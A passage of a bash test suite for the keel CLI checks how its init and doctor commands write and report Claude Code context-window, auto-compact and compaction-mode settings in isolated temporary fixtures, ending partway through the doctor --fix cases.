#!/usr/bin/env bash
# Tests for bin/keel, part 3 of 5: the marketplace declaration, the nudge hook, staleness, the
# permission guardrails, the handoff, and keel scan --push. Shared helpers and fixtures are in
# tests/keel-test-lib.sh, which says why SC2015 is safe here.
#
# Run from the repository root.

# shellcheck disable=SC2015
# shellcheck disable=SC2016
set -uo pipefail; . "$(dirname "${BASH_SOURCE[0]}")/grep-quiet.sh"
# shellcheck source=tests/keel-test-lib.sh
. "$(dirname "${BASH_SOURCE[0]}")/keel-test-lib.sh"

# ---- the marketplace declaration keel init must not make ------------------
# A marketplace source says where this reader gets keel from, which is a fact about a machine and
# not about a project. Committed to a repository it asserts one answer for everyone who clones it,
# and it was wrong two ways at once: a reader outside the GitHub org cannot reach a private repo,
# and at project scope it shadowed the user's own declaration. Measured on the author's machine:
# user settings declared `gbi` as a directory source at the working repo, and known_marketplaces.json
# had resolved `gbi` to the github source with a clone of the merged main, so every keel project was
# loading published skills rather than the ones being edited.
#
# The working case is in the same function: every @claude-plugins-official plugin is enabled with no
# marketplace declaration at all and resolves fine, because that marketplace is known at user level.
d="$(fixture node-ts)"
( cd "$d" && "$KEEL" init -y >/dev/null 2>&1 )
python3 -c "
import json,sys
s=json.load(open('$d/.claude/settings.json'))
sys.exit(0 if 'extraKnownMarketplaces' not in s else 1)" \
  && ok "init declares no marketplace source in the committed settings" \
  || bad "marketplace" "init wrote extraKnownMarketplaces, which is a per-machine fact"

# Three keys out of the one profile in one read. Terse is the default a project gets without
# asking, and the key is written explicitly rather than left absent and defaulted, so a reader can
# see it and change it without first knowing it exists. explain_level is written for the same
# reason: technical is what a project gets without asking.
#
# The watchdog cannot read the window from a session, so gates.context_window is the only correct
# mechanism and nothing wrote it. 200000 is conservative and sometimes wrong, which is acceptable
# only because a configured window is a floor: a larger session raises it in flight rather than
# being stopped at 85% of the wrong number.
{ read -r response_style; read -r explain_level; read -r context_window; } <<EOF
$(prof_of "$d" conventions.response_style conventions.explain_level gates.context_window)
EOF
[ "$response_style" = terse ] \
  && ok "init writes conventions.response_style=terse" \
  || bad "response_style" "init did not write terse"

[ "$explain_level" = technical ] \
  && ok "init writes conventions.explain_level=technical" \
  || bad "explain_level" "init did not write technical"

[ "$context_window" = 200000 ] \
  && ok "init writes gates.context_window=200000" \
  || bad "context_window" "init did not write gates.context_window"

# gates.context_window was already declared by the schema, which is why writing it into init's
# output needed no SCHEMA_VERSION bump. This pins that fact rather than the version number it
# happened to sit at: the literal 1 was unsatisfiable by any legitimate bump, and it blocked the
# first one that came along (conventions.explain_level, 2026-08-18, which does add a key path and
# therefore does require the bump the fingerprint rule demands).
python3 -c "
import json,sys
g=json.load(open('$ROOT/templates/profile.schema.json'))['properties']['gates']['properties']
sys.exit(0 if 'context_window' in g else 1)" \
  && ok "context_window is schema-declared, so writing it needed no bump" \
  || bad "context_window" "gates.context_window is no longer declared by the schema"

# Re-running init is how a project picks up new keel defaults, and it must not quietly downgrade a
# 1M project to a 200000 window on the way. merge_profile gives a non-empty human value precedence;
# nothing asserted it for this key.
e="$(fixture node-ts)"
( cd "$e" && "$KEEL" init -y >/dev/null 2>&1 )
python3 - "$e" <<'PY2'
import json,sys,pathlib
p=pathlib.Path(sys.argv[1])/".keel/profile.json"; d=json.loads(p.read_text())
d["gates"]["context_window"]=1000000
p.write_text(json.dumps(d,indent=2)+"\n")
PY2
( cd "$e" && "$KEEL" init -y >/dev/null 2>&1 )
python3 -c "
import json,sys
sys.exit(0 if json.load(open('$e/.keel/profile.json'))['gates']['context_window']==1000000 else 1)" \
  && ok "re-running init preserves a hand-set context_window" \
  || bad "context_window" "re-init overwrote a human value, downgrading a 1m project"

( cd "$e" && "$KEEL" init --force -y >/dev/null 2>&1 )
python3 -c "
import json,sys
sys.exit(0 if json.load(open('$e/.keel/profile.json'))['gates']['context_window']==200000 else 1)" \
  && ok "init --force replaces context_window, as it replaces the rest of the profile" \
  || bad "context_window" "--force left the old value"

# And the downgrade --force just performed is recoverable in flight, which is the only reason it is
# acceptable behaviour rather than a defect.
got="$(env -u KEEL_CONTEXT_WINDOW python3 -c "
import sys
sys.path.insert(0, '$ROOT/lib')
import context_watch
print(context_watch.window_for('claude-opus-5', observed=400000, configured=200000))
")"
[ "$got" = "1000000" ] && ok "a force-downgraded window is raised again by observation" \
  || bad "context_window" "got $got: --force would strand a 1m project at 200000"
rm -rf "$e"

# Four places describe how the window is decided and all four said an explicit setting simply wins.
# That stopped being true when the profile key became a floor. A description that is wrong is worse
# than none: it is read once and believed.
f="$(fixture node-ts)"
( cd "$f" && "$KEEL" init -y >/dev/null 2>&1 )
out="$( cd "$f" && "$KEEL" doctor 2>&1 )"
case "$out" in
  *"context watchdog available (window 200000"*) ok "doctor names the configured window" ;;
  *) bad "doctor window" "did not name the configured window" ;;
esac
case "$out" in
  *raised*) ok "doctor says the configured window can be raised by observation" ;;
  *) bad "doctor window" "doctor still presents the configured window as final" ;;
esac

python3 - "$f" <<'PY2'
import json,sys,pathlib
p=pathlib.Path(sys.argv[1])/".keel/profile.json"; d=json.loads(p.read_text())
del d["gates"]["context_window"]
p.write_text(json.dumps(d,indent=2)+"\n")
PY2
out="$( cd "$f" && "$KEEL" doctor 2>&1 )"
case "$out" in
  *"window assumed 200000"*) ok "doctor still explains an unset window for older profiles" ;;
  *) bad "doctor window" "the unset branch stopped being reachable or accurate" ;;
esac
rm -rf "$f"

grep -q 'floor' templates/profile.schema.json \
  && ok "the gates.context_window description describes the floor" \
  || bad "schema doc" "the schema still describes a configured window as simply winning"

# The bound must not be silent. It exists because a mistyped window disables the watchdog without
# saying so, and a bound that clamps without saying so has moved that failure rather than fixed it.
g="$(fixture node-ts)"
( cd "$g" && "$KEEL" init -y >/dev/null 2>&1 )
python3 - "$g" <<'PY3'
import json,sys,pathlib
p=pathlib.Path(sys.argv[1])/".keel/profile.json"; d=json.loads(p.read_text())
d["gates"]["context_window"]=200000000
p.write_text(json.dumps(d,indent=2)+"\n")
PY3
out="$( cd "$g" && "$KEEL" doctor 2>&1 )"
case "$out" in *200000000*) ok "doctor names the configured value it bounded" ;;
  *) bad "bound report" "doctor did not name the configured 200000000" ;; esac
case "$out" in *1000000*) ok "doctor names the value actually in use" ;;
  *) bad "bound report" "doctor did not name the bounded 1000000" ;; esac

python3 - "$g" <<'PY3'
import json,sys,pathlib
p=pathlib.Path(sys.argv[1])/".keel/profile.json"; d=json.loads(p.read_text())
d["gates"]["context_window"]=1000000
p.write_text(json.dumps(d,indent=2)+"\n")
PY3
out="$( cd "$g" && "$KEEL" doctor 2>&1 )"
case "$out" in *"above the largest"*) bad "bound report" "doctor warned about a legitimate 1000000" ;;
  *) ok "doctor says nothing about bounding a window at the maximum" ;; esac
rm -rf "$g"

# Doctor must report the window the watchdog will actually use, not the number in the file. The
# profile key is a floor: it raises the starting window and never lowers it, so a value at or below
# the default is discarded. Reporting it as though it were in force tells someone who lowered the
# window to get an earlier pause that it worked, when nothing changed.
h="$(fixture node-ts)"
( cd "$h" && "$KEEL" init -y >/dev/null 2>&1 )
python3 - "$h" <<'PY4'
import json,sys,pathlib
p=pathlib.Path(sys.argv[1])/".keel/profile.json"; d=json.loads(p.read_text())
d["gates"]["context_window"]=50000
p.write_text(json.dumps(d,indent=2)+"\n")
PY4
out="$( cd "$h" && "$KEEL" doctor 2>&1 )"
case "$out" in *"window 50000 from gates"*) bad "doctor window" "doctor reports 50000 as in force; the watchdog uses 200000" ;;
  *) ok "doctor does not report a below-default window as the one in use" ;; esac
case "$out" in *200000*) ok "doctor names the window actually in force for a below-default setting" ;;
  *) bad "doctor window" "doctor did not name 200000, the window really in use" ;; esac

# And the environment override is what doctor must report when it is set, since it beats the file.
out="$( cd "$h" && KEEL_CONTEXT_WINDOW=500000 "$KEEL" doctor 2>&1 )"
case "$out" in *KEEL_CONTEXT_WINDOW*500000*|*500000*KEEL_CONTEXT_WINDOW*) ok "doctor reports the environment override when it is set" ;;
  *) bad "doctor window" "doctor ignored KEEL_CONTEXT_WINDOW while claiming it overrides" ;; esac
rm -rf "$h"

# The thresholds are taken of the point where compaction fires, the auto-compact window less 33000
# tokens, not of the full window, so doctor names that window, where it came from and the point. Every run is scoped to a HOME under the test's own directory with the
# variables that choose the window removed, so the real user's settings and shell never reach it;
# a case adds back only the variable it tests.
k="$(fixture node-ts)"
( cd "$k" && "$KEEL" init -y >/dev/null 2>&1 )
kw="$(mktemp -d)"; [ -d "$kw" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }
mkdir -p "$kw/home"
acw_doctor() {   # acw_doctor [NAME=VALUE...]: doctor's auto-compact line, or nothing
    ( cd "$k" && env -u CLAUDE_CODE_AUTO_COMPACT_WINDOW -u KEEL_CONTEXT_WINDOW -u CLAUDE_CONFIG_DIR \
        HOME="$kw/home" "$@" "$KEEL" doctor 2>&1 ) | grep 'auto-compact window'
}
line="$(acw_doctor)"
case "$line" in *"auto-compact window 400000"*"Claude Code's default"*) ok "doctor names the 400000 default auto-compact window" ;;
  *) bad "auto-compact window" "no default line: '$line'" ;; esac
case "$line" in *"automatic compaction"*lower*) ok "doctor says a session's own compaction can lower the default" ;;
  *) bad "auto-compact window" "the default line does not say compaction can lower it: '$line'" ;; esac
case "$line" in *KEEL_CONTEXT_WINDOW*) bad "auto-compact window" "named KEEL_CONTEXT_WINDOW with it unset: '$line'" ;;
  *) ok "doctor names no KEEL_CONTEXT_WINDOW override when it is unset" ;; esac
# The thresholds are taken of the point where compaction fires, the window less 33000 tokens.
case "$line" in *"auto-compact window 400000"*"compaction fires at 367000"*) ok "doctor names the 367000 compaction point" ;;
  *) bad "compaction point" "the default line does not name 367000: '$line'" ;; esac

# Each per-model value is named with its key and file (PRD FR-12); with none, no such line.
pm_doctor() {   # pm_doctor: doctor's per-model lines, or nothing
    ( cd "$k" && env -u CLAUDE_CODE_AUTO_COMPACT_WINDOW -u KEEL_CONTEXT_WINDOW -u CLAUDE_CONFIG_DIR \
        HOME="$kw/home" "$KEEL" doctor 2>&1 ) | grep 'per-model'
}
line="$(pm_doctor)"
[ -z "$line" ] && ok "doctor names no per-model value where none is set" \
  || bad "per-model window" "a per-model line with none set: '$line'"
python3 - "$k" <<'PY7'
import json,sys,pathlib
p=pathlib.Path(sys.argv[1])/".claude/settings.json"; d=json.loads(p.read_text())
d["modelSettings"]={"claude-opus-5-5":{"autoCompactWindow":250000}}
p.write_text(json.dumps(d,indent=2)+"\n")
PY7
line="$(pm_doctor)"
case "$line" in *250000*claude-opus-5-5*".claude/settings.json"*) ok "doctor names a per-model value with its key and file" ;;
  *) bad "per-model window" "per-model value not named: '$line'" ;; esac
case "$(acw_doctor)" in *"auto-compact window 400000"*"Claude Code's default"*) ok "a per-model value leaves doctor's 1M line as it was" ;;
  *) bad "per-model window" "the 1M line moved: '$(acw_doctor)'" ;; esac
python3 - "$k" <<'PY8'
import json,sys,pathlib
p=pathlib.Path(sys.argv[1])/".claude/settings.json"; d=json.loads(p.read_text())
del d["modelSettings"]
p.write_text(json.dumps(d,indent=2)+"\n")
PY8

line="$(acw_doctor CLAUDE_CODE_AUTO_COMPACT_WINDOW=600k)"
case "$line" in *600000*CLAUDE_CODE_AUTO_COMPACT_WINDOW*) ok "doctor names the auto-compact window from the variable" ;;
  *) bad "auto-compact window" "variable not named: '$line'" ;; esac

line="$(acw_doctor KEEL_CONTEXT_WINDOW=500000)"
case "$line" in *"auto-compact window 400000"*KEEL_CONTEXT_WINDOW*) ok "doctor says KEEL_CONTEXT_WINDOW overrides the auto-compact window" ;;
  *) bad "auto-compact window" "KEEL_CONTEXT_WINDOW not named on the line: '$line'" ;; esac

# The line is worked out as for a 1M session, so it says so rather than overstate a 200K one.
line="$(acw_doctor)"
case "$line" in *"for a 1M session"*) ok "doctor's auto-compact line says it is for a 1M session" ;;
  *) bad "auto-compact window" "the line does not say it is for a 1M session: '$line'" ;; esac

# The watchdog reads a KEEL_CONTEXT_WINDOW that is not a positive number as unset, so doctor does too.
for zero in 0 000; do
    out="$( cd "$k" && env -u CLAUDE_CODE_AUTO_COMPACT_WINDOW -u CLAUDE_CONFIG_DIR HOME="$kw/home" \
        KEEL_CONTEXT_WINDOW="$zero" "$KEEL" doctor 2>&1 )"
    case "$out" in *"from KEEL_CONTEXT_WINDOW"*|*"KEEL_CONTEXT_WINDOW overrides"*)
        bad "doctor window" "KEEL_CONTEXT_WINDOW=$zero named as an override: $(printf '%s\n' "$out" | grep KEEL_CONTEXT_WINDOW)" ;;
      *) ok "doctor treats KEEL_CONTEXT_WINDOW=$zero as unset" ;; esac
done

# A malformed variable or settings file is passed over, never a traceback.
printf '{' > "$k/.claude/settings.local.json"
out="$( cd "$k" && env -u KEEL_CONTEXT_WINDOW -u CLAUDE_CONFIG_DIR HOME="$kw/home" \
    CLAUDE_CODE_AUTO_COMPACT_WINDOW=lots "$KEEL" doctor 2>&1 )"
case "$out" in *Traceback*) bad "auto-compact window" "a malformed source printed a traceback" ;;
  *"auto-compact window 400000"*) ok "doctor passes over a malformed variable and settings file" ;;
  *) bad "auto-compact window" "a malformed source lost the default line" ;; esac
rm -f "$k/.claude/settings.local.json"

# The two user-level sources: the user settings file under HOME, and settings.json in
# CLAUDE_CONFIG_DIR where that is set, here on the one command alone. The user settings file sits
# under the scoped home, $kw/home, never the real one, and its path is built from parts.
mkdir -p "$kw/home/.claude" "$kw/conf"
usersettings="$kw/home/.claude/settings.json"
printf '{"autoCompactWindow":700000}\n' > "$usersettings"
line="$(acw_doctor)"
case "$line" in *700000*"the user settings file"*) ok "doctor names the auto-compact window from the user settings file" ;;
  *) bad "auto-compact window" "user settings file not named: '$line'" ;; esac
printf '{"autoCompactWindow":800000}\n' > "$kw/conf/settings.json"
line="$(acw_doctor CLAUDE_CONFIG_DIR="$kw/conf")"
case "$line" in *800000*CLAUDE_CONFIG_DIR*) ok "doctor names the auto-compact window from CLAUDE_CONFIG_DIR" ;;
  *) bad "auto-compact window" "CLAUDE_CONFIG_DIR not named: '$line'" ;; esac
rm -f "$usersettings" "$kw/conf/settings.json"

python3 - "$k" <<'PY5'
import json,sys,pathlib
p=pathlib.Path(sys.argv[1])/".claude/settings.json"; d=json.loads(p.read_text())
d["autoCompactWindow"]=300000
p.write_text(json.dumps(d,indent=2)+"\n")
PY5
line="$(acw_doctor)"
case "$line" in *300000*".claude/settings.json"*) ok "doctor names the auto-compact window from a settings file" ;;
  *) bad "auto-compact window" "settings file not named: '$line'" ;; esac

python3 - "$k" <<'PY6'
import json,sys,pathlib
p=pathlib.Path(sys.argv[1])/".keel/profile.json"; d=json.loads(p.read_text())
d["gates"]["context_watch"]=False
p.write_text(json.dumps(d,indent=2)+"\n")
PY6
line="$(acw_doctor)"
[ -z "$line" ] && ok "doctor prints no auto-compact line with the watchdog off" \
  || bad "auto-compact window" "a line with the watchdog off: '$line'"
rm -rf "$k" "$kw"

# The compaction mode (ADR-0019, Amended). Doctor names it beside the window: new where Claude Code
# is at the ledger's local_auto_compact_window version or later and keel's enable marker exists,
# else the stop and handoff, saying why. Every run has HOME, XDG_STATE_HOME, TMPDIR and
# CLAUDE_CONFIG_DIR under the case's own directory and the variables that choose the mode removed,
# so the person's own state, settings and session never reach it; a case adds back what it tests.
mw="$(mktemp -d)"; [ -d "$mw" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }
mkdir -p "$mw/home" "$mw/state" "$mw/tmp" "$mw/conf" "$mw/bin"
m="$(fixture node-ts)"
( cd "$m" && "$KEEL" init -y >/dev/null 2>&1 )
# The marker is keyed on the project's real path, so through the macOS /var symlink too.
m_real="$(cd "$m" && pwd -P)"
m_marker="$mw/state/keel/auto-compact/${m_real//\//_}"
# Doctor's own handoff-seen marker is keyed as session-start keys handoff-seen, on PWD.
m_seen="$mw/state/keel/handoff-seen-doctor/${m//\//_}"
mode_run() {   # mode_run <claude version, or empty for none> [NAME=VALUE...]: doctor, streams apart
    local v="$1"; shift
    printf '#!/bin/sh\necho "%s (Claude Code)"\n' "$v" > "$mw/bin/claude"
    chmod +x "$mw/bin/claude"
    "$mw/bin/claude" >/dev/null     # warmed, as tests/keel-test-lib.sh warms its stub
    ( cd "$m" && env -u CLAUDE_CODE_AUTO_COMPACT_WINDOW -u KEEL_CONTEXT_WINDOW -u KEEL_CONTEXT_HANDOFF \
        -u CLAUDECODE -u CLAUDE_PID HOME="$mw/home" XDG_STATE_HOME="$mw/state" TMPDIR="$mw/tmp" \
        CLAUDE_CONFIG_DIR="$mw/conf" KEEL_CLAUDE="$mw/bin/claude" "$@" "$KEEL" doctor --fast )
}
mode_doctor() { mode_run "$@" 2>&1; }   # the same, as one stream
mode_line() { printf '%s\n' "$1" | grep 'compaction mode:'; }
set_marker() { mkdir -p "$(dirname "$m_marker")"; printf '%s %s\n' "$1" "$2" > "$m_marker"; }

set_marker 1000000000 2.1.346
line="$(mode_line "$(mode_doctor 2.1.346)")"
case "$line" in
  "ok    compaction mode: new"*400000*367000*"Claude Code's default"*) ok "doctor's mode line: 2.1.346 and a marker is new, with the window, the point and who set it" ;;
  *) bad "doctor's mode line: 2.1.346 and a marker is new, with the window, the point and who set it" "line: ${line:-<none>}" ;;
esac
printf '%s\n' "$line" | grep -qE '^(ok|WARN) +Claude Code [0-9]' \
  && bad "doctor's mode line never reads as the version line" "line: $line" \
  || ok "doctor's mode line never reads as the version line"

rm -f "$m_marker"
line="$(mode_line "$(mode_doctor 2.1.346)")"
case "$line" in
  "WARN  compaction mode: "*"not enabled"*"keel doctor --fix"*) ok "doctor's mode line: 2.1.346 with no marker warns it is not enabled, naming keel doctor --fix" ;;
  *) bad "doctor's mode line: 2.1.346 with no marker warns it is not enabled, naming keel doctor --fix" "line: ${line:-<none>}" ;;
esac

line="$(mode_line "$(mode_doctor 2.1.328)")"
case "$line" in
  "ok    compaction mode: stop and handoff"*2.1.328*2.1.329*) ok "doctor's mode line: 2.1.328 is stop and handoff, saying why" ;;
  *) bad "doctor's mode line: 2.1.328 is stop and handoff, saying why" "line: ${line:-<none>}" ;;
esac
line="$(mode_line "$(mode_doctor "")")"
case "$line" in
  "ok    compaction mode: stop and handoff"*"version is unknown"*) ok "doctor's mode line: no version is stop and handoff, saying why" ;;
  *) bad "doctor's mode line: no version is stop and handoff, saying why" "line: ${line:-<none>}" ;;
esac

# Inside a session: this test's own shell stands for the Claude Code process. Its start, to the
# second, as the watchdog reads it; a marker in that same second is not strictly before it.
m_start="$(LC_ALL=C ps -o lstart= -p $$ | python3 -c 'import sys,time; print(int(time.mktime(time.strptime(" ".join(sys.stdin.read().split()), "%a %b %d %H:%M:%S %Y"))))')"
m_keeps="this session keeps the stop and handoff until it is restarted"
for c in "9999999999 a marker after the session started" "$m_start a marker in the session's start second"; do
    set_marker "${c%% *}" 2.1.346
    line="$(mode_line "$(mode_doctor 2.1.346 CLAUDE_PID=$$)")"
    case "$line" in
      "ok    compaction mode: new"*"$m_keeps"*) ok "inside a session started before the marker, the mode line says it keeps the stop and handoff: ${c#* }" ;;
      *) bad "inside a session started before the marker, the mode line says it keeps the stop and handoff: ${c#* }" "line: ${line:-<none>}" ;;
    esac
done
set_marker 1000000000 2.1.346
line="$(mode_line "$(mode_doctor 2.1.346 CLAUDE_PID=$$)")"
case "$line" in
  *"$m_keeps"*) bad "inside a session started after the marker, the mode line adds nothing" "line: $line" ;;
  "ok    compaction mode: new"*) ok "inside a session started after the marker, the mode line adds nothing" ;;
  *) bad "inside a session started after the marker, the mode line adds nothing" "line: ${line:-<none>}" ;;
esac

# The marker is read as lib/context_watch.py's read_marker reads it: the whole file split on
# whitespace, exactly two fields, the first all digits. Each marker here is put to read_marker too,
# so doctor's answer is checked against the watchdog's and not only against this list: outside a
# session, a marker read_marker returns is new and one it refuses is not enabled. A 20-digit epoch
# is a marker to it, int() takes any length, though one test's integers cannot hold.
py_marker() {   # py_marker: "yes" when read_marker finds the case's marker, else "no"
    ( cd "$m" && env HOME="$mw/home" XDG_STATE_HOME="$mw/state" python3 -c '
import os, sys
sys.path.insert(0, sys.argv[1])
import context_watch
print("no" if context_watch.read_marker(os.getcwd()) is None else "yes")' "$ROOT/lib" )
}
for c in "abc 2.1.346|no|an epoch that is not digits" "1000000000 2.1.346 extra|no|three fields" \
         "1000000000|no|one field" "1000000000\n2.1.346|yes|two fields on two lines" \
         "1000000000 2.1.346\nextra|no|a third field on a second line" \
         "99999999999999999999 2.1.346|yes|a 20-digit epoch"; do
    want="${c#*|}"; what="${want#*|}"; want="${want%%|*}"
    mkdir -p "$(dirname "$m_marker")"; printf '%b\n' "${c%%|*}" > "$m_marker"
    py="$(py_marker)"
    line="$(mode_line "$(mode_doctor 2.1.346)")"
    case "$want:$py:$line" in
      "yes:yes:ok    compaction mode: new"*|"no:no:WARN  compaction mode: "*"not enabled"*) ok "doctor reads the marker as read_marker does: $what" ;;
      *) bad "doctor reads the marker as read_marker does: $what" "want $want, read_marker $py, line: ${line:-<none>}" ;;
    esac
done
# Inside a session that 20-digit epoch is after the start, as _mode has it, and says so without an
# error from comparing it.
line="$(mode_line "$(mode_run 2.1.346 CLAUDE_PID=$$ 2>"$mw/err")")"
case "$line" in
  "ok    compaction mode: new"*"$m_keeps"*) [ -s "$mw/err" ] \
      && bad "inside a session, a 20-digit epoch is after its start, with nothing on stderr" "stderr: $(cat "$mw/err")" \
      || ok "inside a session, a 20-digit epoch is after its start, with nothing on stderr" ;;
  *) bad "inside a session, a 20-digit epoch is after its start, with nothing on stderr" "line: ${line:-<none>}" ;;
esac

# A CLAUDE_PID whose start cannot be read (99999999 is above any pid macOS or Linux hands out, and
# a pid that is not digits names no process) is a session the watchdog treats as old, as _mode
# has it, so the line says this session keeps the stop and handoff, and nothing reaches stderr.
m_unread="This session keeps the stop and handoff because its start cannot be read"
set_marker 1000000000 2.1.346
for c in "99999999|a pid ps cannot give" "abc|a pid that is not digits"; do
    line="$(mode_line "$(mode_run 2.1.346 CLAUDE_PID="${c%%|*}" 2>"$mw/err")")"
    case "$line" in
      "ok    compaction mode: new"*"$m_unread"*) [ -s "$mw/err" ] \
          && bad "a session whose start cannot be read keeps the stop and handoff, with nothing on stderr: ${c#*|}" "stderr: $(cat "$mw/err")" \
          || ok "a session whose start cannot be read keeps the stop and handoff, with nothing on stderr: ${c#*|}" ;;
      *) bad "a session whose start cannot be read keeps the stop and handoff, with nothing on stderr: ${c#*|}" "line: ${line:-<none>}" ;;
    esac
done

# A relative XDG_STATE_HOME names no fixed place, so the marker is the one under HOME, as
# marker_path has it, and never one under the project's own directory.
m_home_marker="$mw/home/.local/state/keel/auto-compact/${m_real//\//_}"
rm -f "$m_marker"; mkdir -p "$(dirname "$m_home_marker")"; printf '1000000000 2.1.346\n' > "$m_home_marker"
line="$(mode_line "$(mode_doctor 2.1.346 XDG_STATE_HOME=state)")"
case "$line" in
  "ok    compaction mode: new"*) ok "a relative XDG_STATE_HOME reads the marker under HOME" ;;
  *) bad "a relative XDG_STATE_HOME reads the marker under HOME" "line: ${line:-<none>}" ;;
esac
rm -rf "$mw/home/.local" "$m/state"

# KEEL_CONTEXT_HANDOFF=on keeps the stop and handoff whatever the marker says, as _mode has it.
set_marker 1000000000 2.1.346
line="$(mode_line "$(mode_doctor 2.1.346 KEEL_CONTEXT_HANDOFF=on)")"
case "$line" in
  "ok    compaction mode: stop and handoff, forced on by KEEL_CONTEXT_HANDOFF=on"*) ok "KEEL_CONTEXT_HANDOFF=on: the mode line says the variable forces the stop and handoff" ;;
  *) bad "KEEL_CONTEXT_HANDOFF=on: the mode line says the variable forces the stop and handoff" "line: ${line:-<none>}" ;;
esac

# A marker below the gate is removed and said so, once; an unknown version never removes it.
out="$(mode_doctor "")"
[ -f "$m_marker" ] && ok "an unknown version leaves the marker in place" \
  || bad "an unknown version leaves the marker in place" "removed: $(printf '%s\n' "$out" | grep -i removed)"
out="$(mode_doctor 2.1.328)"
if [ -e "$m_marker" ]; then
    bad "2.1.328 with a marker: doctor removes it and says so" "the marker is still there"
else
    case "$out" in
      *"removed the enable marker"*2.1.328*) ok "2.1.328 with a marker: doctor removes it and says so" ;;
      *) bad "2.1.328 with a marker: doctor removes it and says so" "removed it silently" ;;
    esac
fi
out="$(mode_doctor 2.1.328)"
case "$out" in
  *"removed the enable marker"*) bad "2.1.328, the next run says nothing about removing" "$(printf '%s\n' "$out" | grep 'removed the enable marker')" ;;
  *) ok "2.1.328, the next run says nothing about removing" ;;
esac

# A leftover handoff is named once in the new mode, never in the old.
printf '# Session handoff\nA decision recorded nowhere else.\n' > "$m/.keel/handoff.md"
out="$(mode_doctor 2.1.328)"
case "$out" in
  *"left over"*) bad "in the stop and handoff mode, doctor does not name the handoff as left over" "$(printf '%s\n' "$out" | grep 'left over')" ;;
  *) ok "in the stop and handoff mode, doctor does not name the handoff as left over" ;;
esac
set_marker 1000000000 2.1.346
out="$(mode_doctor 2.1.346)"
case "$out" in
  *".keel/handoff.md is left over"*"real home"*"before discarding it"*) ok "a leftover handoff in the new mode is named with the rule to move its durable content first" ;;
  *) bad "a leftover handoff in the new mode is named with the rule to move its durable content first" "$(printf '%s\n' "$out" | grep handoff)" ;;
esac
out="$(mode_doctor 2.1.346)"
case "$out" in
  *"left over"*) bad "the next run, the handoff unchanged, does not name it again" "$(printf '%s\n' "$out" | grep 'left over')" ;;
  *) ok "the next run, the handoff unchanged, does not name it again" ;;
esac
[ -e "$m_seen" ] && [ ! -e "$mw/state/keel/handoff-seen/${m//\//_}" ] \
  && ok "doctor keeps its own seen marker, handoff-seen-doctor, and leaves session start's alone" \
  || bad "doctor keeps its own seen marker, handoff-seen-doctor, and leaves session start's alone" "$(find "$mw/state" -type f)"

# --json carries the new lines, and the new mode costs no python3 start beyond tests/test-keel.sh's
# limit of ten.
out="$( cd "$m" && env -u CLAUDE_CODE_AUTO_COMPACT_WINDOW -u KEEL_CONTEXT_WINDOW -u KEEL_CONTEXT_HANDOFF \
    -u CLAUDECODE HOME="$mw/home" XDG_STATE_HOME="$mw/state" TMPDIR="$mw/tmp" CLAUDE_CONFIG_DIR="$mw/conf" \
    KEEL_CLAUDE="$mw/bin/claude" CLAUDE_PID=$$ "$KEEL" doctor --fast --json 2>/dev/null )"
printf '%s' "$out" | python3 -c '
import json,sys
d=json.load(sys.stdin)
sys.exit(0 if any(f["message"].startswith("compaction mode: new") for f in d["findings"]) else 1)' \
  && ok "doctor --json carries the compaction mode line" \
  || bad "doctor --json carries the compaction mode line" "${out:0:200}"
cat > "$mw/bin/python3" <<SHIM
#!/bin/sh
printf 'x\n' >> "$mw/count"
exec "$(command -v python3)" "\$@"
SHIM
chmod +x "$mw/bin/python3"; : > "$mw/count"
mode_doctor 2.1.346 CLAUDE_PID=$$ PATH="$mw/bin:$PATH" >/dev/null
spawns="$(grep -c x "$mw/count" 2>/dev/null || true)"
[ "${spawns:-99}" -ge 1 ] && [ "${spawns:-99}" -le 10 ] \
  && ok "doctor in the new mode, inside a session, starts python3 at most 10 times ($spawns)" \
  || bad "doctor in the new mode, inside a session, starts python3 at most 10 times" "started it ${spawns:-0} times"
rm -rf "$m" "$mw"

# Enabling the mode (FR-01, FR-15, NFR-01): keel doctor --fix, keel init and keel new, on a Claude
# Code at the ledger's local_auto_compact_window version or later, run lib/context_watch.py enable
# and print its line; after `wrote` they say running sessions must restart, and this one too when
# CLAUDECODE is set. Every run is isolated as the mode cases above are; the fixtures are inited by
# the suite's stub, whose version is below the gate, so each starts with no window and no marker.
fw="$(mktemp -d)"; [ -d "$fw" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }
mkdir -p "$fw/home" "$fw/state" "$fw/tmp" "$fw/conf" "$fw/bin"
fx_run() {   # fx_run <claude version> <dir> [NAME=VALUE...] <command...>: isolated, streams together
    local v="$1" dir="$2"; shift 2
    printf '#!/bin/sh\necho "%s (Claude Code)"\n' "$v" > "$fw/bin/claude"
    chmod +x "$fw/bin/claude"
    "$fw/bin/claude" >/dev/null     # warmed, as tests/keel-test-lib.sh warms its stub
    ( cd "$dir" && env -u CLAUDE_CODE_AUTO_COMPACT_WINDOW -u KEEL_CONTEXT_WINDOW -u KEEL_CONTEXT_HANDOFF \
        -u CLAUDECODE -u CLAUDE_PID HOME="$fw/home" XDG_STATE_HOME="$fw/state" TMPDIR="$fw/tmp" \
        CLAUDE_CONFIG_DIR="$fw/conf" KEEL_CLAUDE="$fw/bin/claude" "$@" 2>&1 )
}
fx_marker() { printf '%s/state/keel/auto-compact/%s' "$fw" "$(cd "$1" && pwd -P | tr / _)"; }
fx_window() { python3 -c 'import json,sys; print(json.load(open(sys.argv[1])).get("autoCompactWindow"))' "$1/.claude/settings.local.json" 2>/dev/null; }
fx_inited() { local d; d="$(fixture node-ts)"; ( cd "$d" && "$KEEL" init -y >/dev/null 2>&1 ); printf '%s' "$d"; }
fx_restart="Restart any Claude Code session already running in this project"
fx_this="This session keeps a 1M window and the stop until you restart it"

f="$(fx_inited)"
out="$(fx_run 2.1.346 "$f" "$KEEL" doctor --fast --fix)"
first="$(printf '%s\n' "$out" | head -n1)"
case "$first" in
  *"auto-compact window"*": wrote") [ "$(fx_window "$f")" = 300000 ] && [ -f "$(fx_marker "$f")" ] \
      && ok "doctor --fix on 2.1.346, the file ignored: enable writes the window and the marker, and its line comes first" \
      || bad "doctor --fix on 2.1.346, the file ignored: enable writes the window and the marker, and its line comes first" "window $(fx_window "$f"), marker $(ls "$fw/state/keel/auto-compact" 2>&1)" ;;
  *) bad "doctor --fix on 2.1.346, the file ignored: enable writes the window and the marker, and its line comes first" "first line: $first" ;;
esac
case "$out" in
  *"ok    compaction mode: new"*"keel doctor: "*) ok "doctor --fix then runs doctor as usual, which reports the new mode" ;;
